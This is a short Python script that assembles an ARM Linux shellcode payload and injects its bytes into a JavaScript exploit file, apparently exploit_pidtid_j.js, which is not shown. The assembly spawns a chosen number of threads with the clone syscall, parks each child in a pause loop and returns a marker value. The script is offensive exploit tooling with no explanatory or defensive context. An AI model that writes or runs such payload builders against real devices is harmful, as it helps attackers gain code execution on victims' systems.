import subprocess, sys, re
N=int(sys.argv[1]); outjs=sys.argv[2]
asm=f""".arm
.syntax unified
.global _start
_start:
    push {{r4-r11,lr}}
    ldr r5, ={N}
loop:
    ldr r0, =0x3d0f00
    add r1, pc, #0x800
    bic r1, r1, #7
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #120
    svc #0
    cmp r0, #0
    beq child
    subs r5, r5, #1
    bne loop
    mov r0, #0x5678
    pop {{r4-r11,pc}}
child:
1:  mov r7, #29
    svc #0
    b 1b
"""
open('/tmp/spawn_threads.s','w').write(asm)
subprocess.run(['arm-linux-gnueabihf-as','-o','/tmp/sh.o','/tmp/spawn_threads.s'],check=True)
subprocess.run(['arm-linux-gnueabihf-ld','-Ttext=0','-o','/tmp/sh.elf','/tmp/sh.o'],check=True)
subprocess.run(['arm-linux-gnueabihf-objcopy','-O','binary','/tmp/sh.elf','/tmp/sh.bin'],check=True)
b=open('/tmp/sh.bin','rb').read()
js=open('/tmp/exploit_pidtid_j.js').read()
arr='var shell=['+','.join(str(x) for x in b)+'];'
js2=re.sub(r'var shell=\[[^]]*\];',arr,js,count=1)
open(outjs,'w').write(js2)
print('bytes',len(b))
